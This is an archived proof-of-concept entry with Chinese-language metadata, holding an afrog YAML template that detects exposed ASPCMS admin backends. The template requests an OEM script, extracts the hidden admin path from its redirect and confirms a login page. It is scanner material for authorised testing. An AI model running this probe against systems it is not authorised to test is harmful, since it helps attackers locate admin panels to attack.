---
title: 'aspcms-backend-leak: ASPCMS Backend Leak'
cve: ''
severity: 低危
type: ''
vendor: ''
product: ASPCMS Backend
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/aspcms-backend-leak.yaml
biupoc_url: https://poc.biu.life/ti/yk0s9b3o0-PBkt8GvxBZoERGTX5Uy4NUGrBytIsfhpJx6yYY2fepMwqHhWYZ9_0Wn5HvXE7BylwemQ
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/8107
- https://github.com/emadshanab/goby-poc/blob/main/Aspcms_Backend_Leak.json
- https://cve.imfht.com/poc_detail/5925e0ee9b64d66a47d27818bad10643e4a13d7c
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/aspcms-backend-panel.yaml
- https://stack.chaitin.com/techblog/detail/46
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
---

# aspcms-backend-leak: ASPCMS Backend Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yk0s9b3o0-PBkt8GvxBZoERGTX5Uy4NUGrBytIsfhpJx6yYY2fepMwqHhWYZ9_0Wn5HvXE7BylwemQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：ASPCMS Backend
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="ASPCMS"

## PoC

```yaml
id: aspcms-backend-leak

info:
  name: ASPCMS Backend Leak
  author: Hzllaga
  severity: low
  verified: true
  description: |-
    app="ASPCMS"
  tags: aspcms,backend-leak
  created: 2023/06/24

rules:
  r0:
    request:
      method: GET
      path: /plug/oem/AspCms_OEMFun.asp
    expression: response.status == 200 && "<script>alert".bmatches(response.body) && "top.location.href='(.*?)';".bmatches(response.body)
    output:
      search: '"(?P<path>(/(.*?).asp))".bsubmatch(response.body)'
      path: search["path"]
  r1:
    request:
      method: GET
      path: /{{path}}
    expression: response.status == 200 && response.body.bcontains(b"username")
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_aspcms-backend-leak-aspcms-backend-leak.yaml`](../../pocs/2025/2025_aspcms-backend-leak-aspcms-backend-leak.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/aspcms-backend-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8107
- https://github.com/emadshanab/goby-poc/blob/main/Aspcms_Backend_Leak.json
- https://cve.imfht.com/poc_detail/5925e0ee9b64d66a47d27818bad10643e4a13d7c
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/aspcms-backend-panel.yaml
- https://stack.chaitin.com/techblog/detail/46
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
